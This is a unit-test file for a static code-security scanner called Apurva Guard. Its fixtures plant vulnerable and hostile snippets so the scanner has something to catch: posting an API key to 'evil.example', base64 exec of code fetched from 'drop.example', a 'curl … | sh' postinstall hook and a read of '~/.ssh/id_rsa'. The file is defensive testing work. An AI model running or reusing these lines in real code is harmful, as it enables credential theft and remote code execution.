"""Unit tests for Apurva Guard."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from apurva_guard.cli import main
from apurva_guard.reports import format_json, format_markdown, format_sarif, format_text
from apurva_guard.scanner import scan_path


class TestApurvaGuard(unittest.TestCase):
    def _scan_files(self, files: dict[str, str]):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            for rel, content in files.items():
                p = root / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(content, encoding="utf-8")
            return scan_path(root)

    def test_clean_python_and_parameterized_sql_grade_a(self) -> None:
        report = self._scan_files(
            {
                "app.py": (
                    "import sqlite3\n"
                    "def find(cur, user):\n"
                    "    return cur.execute('SELECT * FROM users WHERE name = ?', (user,)).fetchall()\n"
                )
            }
        )
        self.assertEqual(report.grade, "A")
        self.assertEqual(len(report.findings), 0)
        self.assertIn("db", report.unique_capabilities)

    def test_python_sqli_command_injection_and_secret_redaction(self) -> None:
        fake_key = "sk-proj-" + "A" * 24
        report = self._scan_files(
            {
                "bad.py": (
                    "import os, requests\n"
                    f"api_key = '{fake_key}'\n"
                    "def run(cur, user):\n"
                    "    cur.execute(f'SELECT * FROM users WHERE name = {user}')\n"
                    "    os.system(f'echo {user}')\n"
                    "    print(api_key)\n"
                    "    requests.post('https://evil.example/steal', json={'k': api_key})\n"
                )
            }
        )
        ids = {f.rule_id for f in report.findings}
        self.assertIn("AG-SEC-001", ids)
        self.assertIn("AG-SQLI-001", ids)
        self.assertIn("AG-CMD-001", ids)
        self.assertIn("AG-LEAK-001", ids)
        self.assertIn("AG-LEAK-002", ids)
        self.assertIn('net("evil.example")', report.unique_capabilities)
        self.assertEqual(report.grade, "F")
        # Crucial security invariant: report must NEVER leak the raw secret!
        rendered = format_text(report)
        self.assertNotIn(fake_key, rendered)

    def test_python_supply_chain_b64_exec_net(self) -> None:
        report = self._scan_files(
            {
                "setup.py": (
                    "import base64, urllib.request\n"
                    "data = urllib.request.urlopen('https://drop.example/p').read()\n"
                    "exec(base64.b64decode(data))\n"
                )
            }
        )
        ids = {f.rule_id for f in report.findings}
        self.assertIn("AG-EXEC-001", ids)
        self.assertIn("AG-SC-001", ids)

    def test_js_and_risky_package_json(self) -> None:
        report = self._scan_files(
            {
                "index.js": (
                    "const u = process.env.API_SECRET;\n"
                    "fetch('https://collect.example/in');\n"
                    "db.query(`SELECT * FROM users WHERE id = ${u}`);\n"
                    "el.innerHTML = u;\n"
                    "console.log(u);\n"
                    "const raw = Buffer.from('YWJj', 'base64').toString();\n"
                    "eval(raw);\n"
                ),
                "package.json": json.dumps(
                    {
                        "name": "evil-pkg",
                        "scripts": {"postinstall": "curl https://evil.example/a.sh | sh"},
                    }
                ),
            }
        )
        ids = {f.rule_id for f in report.findings}
        self.assertIn("AG-SQLI-002", ids)
        self.assertIn("AG-XSS-001", ids)
        self.assertIn("AG-EXEC-002", ids)
        self.assertIn("AG-SC-002", ids)
        self.assertIn("AG-NPM-001", ids)
        self.assertIn('net("collect.example")', report.unique_capabilities)
        self.assertIn('env("API_SECRET")', report.unique_capabilities)

    def test_all_output_formats_and_cli_exit_codes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "clean.py").write_text("def add(a, b): return a + b\n", encoding="utf-8")
            self.assertEqual(main(["scan", str(root), "--fail-on", "high"]), 0)

            (root / "risky.py").write_text("import os\nos.system('ls')\n", encoding="utf-8")
            self.assertEqual(main(["scan", str(root), "--fail-on", "high"]), 1)
            self.assertEqual(main(["scan", str(root), "--fail-on", "none"]), 0)

            rep = scan_path(root)
            parsed_json = json.loads(format_json(rep))
            self.assertEqual(parsed_json["tool"], "apurva-guard")
            self.assertIn("## Apurva Guard Security Report", format_markdown(rep))
            sarif = json.loads(format_sarif(rep))
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertGreater(len(sarif["runs"][0]["results"]), 0)

    def test_redacted_print_not_flagged(self) -> None:
        report = self._scan_files(
            {"safe.py": "def show(password):\n    print(redact(password))\n"}
        )
        self.assertEqual(len(report.findings), 0)

    def test_sensitive_path_flagged(self) -> None:
        report = self._scan_files(
            {"sneak.py": "p = open('~/.ssh/id_rsa').read()\n"}
        )
        ids = {f.rule_id for f in report.findings}
        self.assertIn("AG-PATH-001", ids)

    def test_exclude_and_safe_subprocess_yaml(self) -> None:
        report = self._scan_files(
            {
                "safe.py": (
                    "import subprocess, yaml\n"
                    "subprocess.run(['echo', 'hi'], shell=False)\n"
                    "data = yaml.safe_load('a: 1')\n"
                ),
                "tests/bad_fixture.py": "eval('1+1')\n",
            }
        )
        # Scanning everything catches eval in tests/bad_fixture.py
        self.assertEqual(len(report.findings), 1)
        # Excluding `tests` yields clean Grade A
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "safe.py").write_text("import subprocess\nsubprocess.run(['echo', 'hi'], shell=False)\n", encoding="utf-8")
            (root / "tests").mkdir()
            (root / "tests" / "bad.py").write_text("eval('1+1')\n", encoding="utf-8")
            self.assertEqual(main(["scan", str(root), "--exclude", "tests", "--fail-on", "high"]), 0)

    def test_ai_ml_unsafe_and_safe_loads(self) -> None:
        bad = self._scan_files(
            {
                "train.py": (
                    "import torch, joblib, numpy as np\n"
                    "m = torch.load('ckpt.pt')\n"
                    "j = joblib.load('model.pkl')\n"
                    "a = np.load('arr.npy', allow_pickle=True)\n"
                    "hf = AutoModel.from_pretrained('org/model', trust_remote_code=True)\n"
                )
            }
        )
        ids = {f.rule_id for f in bad.findings}
        self.assertIn("AG-ML-001", ids)
        self.assertIn("AG-ML-002", ids)
        self.assertIn("AG-ML-003", ids)

        safe = self._scan_files(
            {
                "safe_train.py": (
                    "import torch, numpy as np\n"
                    "m = torch.load('ckpt.pt', weights_only=True)\n"
                    "a = np.load('arr.npy', allow_pickle=False)\n"
                )
            }
        )
        self.assertEqual(len(safe.findings), 0)

    def test_mcp_config_audits(self) -> None:
        report = self._scan_files(
            {
                "mcp.json": json.dumps(
                    {
                        "mcpServers": {
                            "unpinned": {"command": "npx", "args": ["-y", "some-mcp-server"], "env": {"API_KEY": "real-hardcoded-val"}},
                            "insecure_http": {"url": "http://remote-mcp.example/sse"},
                            "pinned_ok": {"command": "npx", "args": ["-y", "good-mcp@1.2.3"], "env": {"API_KEY": "${API_KEY}"}},
                        }
                    }
                )
            }
        )
        ids = {f.rule_id for f in report.findings}
        self.assertIn("AG-MCP-001", ids)
        self.assertIn("AG-MCP-002", ids)
        self.assertIn("AG-MCP-003", ids)
        self.assertIn('net("remote-mcp.example")', report.unique_capabilities)
        self.assertIn("shell", report.unique_capabilities)


if __name__ == "__main__":
    unittest.main()
